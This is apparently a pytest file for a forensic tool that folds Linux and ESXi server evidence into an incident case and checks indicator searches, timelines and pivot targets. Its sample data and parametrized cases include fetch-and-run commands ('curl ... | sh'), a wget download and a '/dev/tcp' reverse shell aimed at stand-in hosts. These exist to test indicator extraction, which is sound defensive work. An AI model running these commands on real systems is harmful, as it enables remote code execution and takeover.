"""Linux and ESXi hosts as hosts of a case (plan, v3.4 and v3.5): a case can be made of them alone, and beside Windows hosts they are searched, dated and lead on."""

import shutil
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from afa import adding, esxi, linux, opening, servers
from afa.case_tools import case_find_indicator, case_ioc_sweep, case_timeline, gather_case_indicators
from afa.cli import app
from afa.correlate import open_case
from afa.gui import create_app
from afa.providers import CaseOfflinePlanner

CASE = "examples/sample-case"
ESX = "examples/sample-esxi"
C2 = "203.0.113.45"                                 # the sample's own control server
HOST = 'S text live:host\n|at 2026-05-02T10:00:00Z\n|now 1777716000\n|uid 0\n|self 900\n|days 30\n|system Linux 6.8 x86_64\n|ticks 100\n|uptime 86400.00 1\n|release "Debian GNU/Linux 13"\nE read \n'
HISTORY = f"#1777715000\nls\n#1777715100\ncurl http://{C2}/a.sh | sh\n#1777715200\nssh root@192.0.2.21\n"
LOG = f"2026-05-02T09:41:00.123456+00:00 web-9 sshd[812]: Accepted password for svc_backup from {C2} port 40022 ssh2\n"


def server(folder: Path, name="web-9", history=HISTORY, log=LOG) -> Path:
    """What AFA's own collector writes of one made-up Linux server."""
    body = [HOST]
    for n, text in (("/etc/hostname", name + "\n"), ("/root/.bash_history", history), ("/var/log/auth.log", log)):
        body.append(f"S text file:{n}\n" + "".join(f"|{x}\n" for x in text.splitlines()) + "E read \n")
    folder.mkdir(parents=True, exist_ok=True)
    p = folder / f"{name}.afa"
    p.write_text("AFA-LINUX 1 1.0.0\n" + "".join(body) + f"Z {len(body)}\n", encoding="utf-8")
    return p


class TestBesideWindows:
    def case(self, tmp_path, **how):
        return open_case(CASE, linux=linux.load(server(tmp_path, **how)))

    def test_an_indicator_of_the_case_is_looked_for_there(self, tmp_path):
        case = self.case(tmp_path)
        found = case_find_indicator(case, C2)
        assert "web-9" in found["hosts_searched"] and next(h for h in found["by_host"] if h["host"] == "web-9")
        s, = case.campaign["servers"]
        assert s["reached"] and {i["value"] for i in s["indicators"]} >= {C2, "svc_backup"}
        assert any(h["host"] == "web-9" for h in case_ioc_sweep(case, from_analysis=True)["by_host"])

    def test_its_rows_stand_on_the_timeline_and_move_nothing_else(self, tmp_path):
        plain, case = open_case(CASE), self.case(tmp_path)
        rows = [r for r in case_timeline(case, host="web-9")["items"]]
        assert rows and all(r["ts"].startswith("2026-05-02T") for r in rows)
        for k in ("pivot_chain", "entry_host", "root_cause", "confidence", "attack", "hosts", "case_id"):
            assert case.campaign[k] == plain.campaign[k]
        assert [r for r in case.campaign["timeline"] if r["host"] != "web-9"] == plain.campaign["timeline"]

    def test_what_stands_out_there_is_looked_for_on_the_others(self, tmp_path):
        case = self.case(tmp_path, history="#1777715100\ncurl http://198.51.100.77/a.sh | sh\n", log="")
        mine = [i for i in gather_case_indicators(case, pivot=True) if i["value"] == "198.51.100.77"]
        assert mine and "analysis of web-9" in mine[0]["origins"][0]

    def test_an_everyday_server_adds_no_indicator(self, tmp_path):
        quiet = LOG.replace(C2, "192.0.2.50").replace("svc_backup", "deploy")
        case = self.case(tmp_path, history="ls\napt update\nssh deploy@192.0.2.30\ncurl https://www.debian.org/\n", log=quiet)
        assert gather_case_indicators(case, pivot=True) == gather_case_indicators(open_case(CASE), pivot=True)
        assert not case.campaign["servers"][0]["reached"] and not case.campaign["servers"][0]["indicators"]

    def test_a_server_with_the_name_of_a_windows_host_is_told_apart(self, tmp_path):
        case = self.case(tmp_path, name="web-01")
        assert case.campaign["servers"][0]["host"] == "web-01 (Linux)" and "WEB-01" in case.evidence


class TestServersAlone:
    @pytest.fixture()
    def folder(self, tmp_path):
        d = tmp_path / "in"
        server(d)
        server(d, "db-7", history="ls\n", log=LOG.replace("web-9", "db-7").replace(C2, "192.0.2.9"))
        return d

    def test_a_folder_of_them_opens_as_a_case(self, folder):
        assert opening.look(folder)["is"] == "case" and opening.look(folder)["servers"] == 2
        got = opening.open_path(folder)
        assert got["kind"] == "case" and sorted(s["host"] for s in got["case"].campaign["servers"]) == ["db-7", "web-9"]
        assert "no Windows host" in got["case"].campaign["root_cause"]
        assert opening.open_path(folder / "web-9.afa")["case"].campaign["servers"][0]["host"] == "web-9"

    def test_a_run_that_broke_off_is_not_opened(self, folder):
        shutil.copy(folder / "web-9.afa", folder / "x-not-finished.afa")
        assert opening.look(folder)["servers"] == 2 and len(opening.open_path(folder)["case"].campaign["servers"]) == 2

    def test_every_page_of_the_console_answers(self, folder):
        client = TestClient(create_app(opening.open_path(folder)))
        assert client.get("/api/mode").json()["mode"] == "case"
        for route in client.app.routes:
            if "GET" in getattr(route, "methods", ()) and "{" not in route.path and not route.path.startswith(("/docs", "/redoc", "/openapi")):
                assert client.get(route.path).status_code < 500, route.path

    def test_the_command_line(self, folder, tmp_path):
        run = lambda *a: CliRunner().invoke(app, list(a))           # noqa: E731
        out = tmp_path / "r.html"
        done = run("case", "--linux", str(folder), "--out", str(out))
        assert done.exit_code == 0 and "web-9" in done.output
        assert "web-9" in out.read_text(encoding="utf-8")
        assert run("case", "--esxi", ESX).exit_code == 0 and run("case").exit_code != 0
        for command in ("targets", "sweep", "complete"):
            assert run(command, "--linux", str(folder), *(["--from-analysis"] if command == "sweep" else [])).exit_code == 0, command

    def test_a_question_is_answered_from_them(self, folder):
        ask = lambda q: CaseOfflinePlanner().investigate(q, opening.open_path(folder)["case"])          # noqa: E731
        a = ask("What happened?")
        assert a.grounded and "web-9 (Linux): 0 finding(s) and 1 lead(s)" in a.text and "db-7 (Linux): nothing stood out" in a.text and "verified host" not in a.text
        assert "1 of 2 host(s): web-9" in ask(f"Is {C2} anywhere?").text

    def test_into_an_engagement(self, folder, tmp_path):
        from afa import engagement as eng
        home = tmp_path / "IR-1"
        eng.start(home, "IR-1")
        got = adding.add(home, {}, "linux", [str(folder)], {"by": "T"})
        assert got["recorded"] == 2 and "web-9.afa" in (home / "evidence-register.jsonl").read_text(encoding="utf-8") and sorted(s["host"] for s in opening.open_path(home)["case"].campaign["servers"]) == ["db-7", "web-9"]

    def test_two_systems_together(self, folder):
        case = open_case([], linux=linux.load(folder), esxi=esxi.load(Path(ESX)))
        assert {s["system"] for s in case.campaign["servers"]} == {"Linux", "ESXi"}
        assert [r["ts"] for r in case.campaign["timeline"]] == sorted(r["ts"] for r in case.campaign["timeline"])


@pytest.mark.parametrize("command,given", [
    (f"curl http://{C2}/a", [(C2, "ipv4")]), ("curl http://192.168.1.9/a", []), ("dig @8.8.8.8 x", []), ("curl https://github.com/a/b", []), ("wget http://bad.example.net/x", [("bad.example.net", "domain")]),
    ("bash -i >& /dev/tcp/bad.example.net/443 0>&1", [("bad.example.net", "domain")]), ("ssh 10.0.0.9", []), ("curl [not shown]", [])])
def test_what_a_command_leads_to(command, given):
    assert servers.named_in(command) == given


class TestWhereItLeadsOn:
    @pytest.mark.parametrize("command,given", [
        ("ssh root@192.0.2.21", ["192.0.2.21"]), ("sudo ssh -p 2222 -i /root/.ssh/k db-7", ["db-7"]), ("ssh -vvv -o StrictHostKeyChecking=no u@db-7.corp.example uname -a", ["db-7.corp.example"]),
        ("scp -r /srv/x backup@nas-1:/in/", ["nas-1"]), ("rsync -avz /srv/ db-7:/srv/", ["db-7"]), ("cd /tmp && ssh db-7", ["db-7"]), ("ssh-copy-id me@db-7", ["db-7"]), ("sftp db-7", ["db-7"]),
        ("cat ~/.ssh/config", []), ("ssh-keygen -t ed25519", []), ("man ssh", []), ("systemctl restart ssh", []), ("ssh", []), ("rsync -a /a/ /b/", []), ("ssh localhost", []), ("scp http://x:/a b", [])])
    def test_the_machine_in_a_command(self, command, given):
        assert servers.reaches(command) == given

    def test_only_from_an_account_that_did_something_telling(self, tmp_path):
        h, = linux.load(server(tmp_path / "a"))
        assert [(x["host"], x["came"], x["user"]) for x in h["onward"]] == [("192.0.2.21", False, "root")]
        h, = linux.load(server(tmp_path / "b", history="ls\nssh root@192.0.2.21\nssh db-7\n"))          # an administrator's day
        assert not h["onward"]

    def test_where_a_guessed_login_came_from(self, tmp_path):
        bad = "".join(f"2026-05-02T09:{m:02d}:00.123456+00:00 web-9 sshd[812]: Failed password for deploy from 192.0.2.50 port 40022 ssh2\n" for m in range(12))
        h, = linux.load(server(tmp_path, history="ls\n", log=bad + LOG.replace("svc_backup", "deploy").replace(C2, "192.0.2.50")))
        assert [(x["host"], x["came"], x["user"]) for x in h["onward"]] == [("192.0.2.50", True, "deploy")]

    def test_they_stand_among_the_machines_to_collect(self, tmp_path):
        from afa.targets import find_targets
        server(tmp_path / "in", history=HISTORY + "ssh 10.0.0.21\nssh DB-02\nssh app-5\nssh web-10\n")
        server(tmp_path / "in", "web-10", history="ls\n", log="")
        case = open_case(CASE, linux=linux.load(tmp_path / "in"))
        got = {t["target"]: t for t in find_targets(case)["items"]}
        assert "web-9" in got["app-5"]["named_by"] and got["app-5"]["tier"] == 1 and "192.0.2.21" in got
        assert not {"web-10", "web-9", "db-02", "DB-02"} & set(got)                                      # what is in the case is not asked for again
        alone = find_targets(open_case([], linux=linux.load(tmp_path / "in")))
        assert {"app-5", "10.0.0.21"} <= {t["target"] for t in alone["items"]}
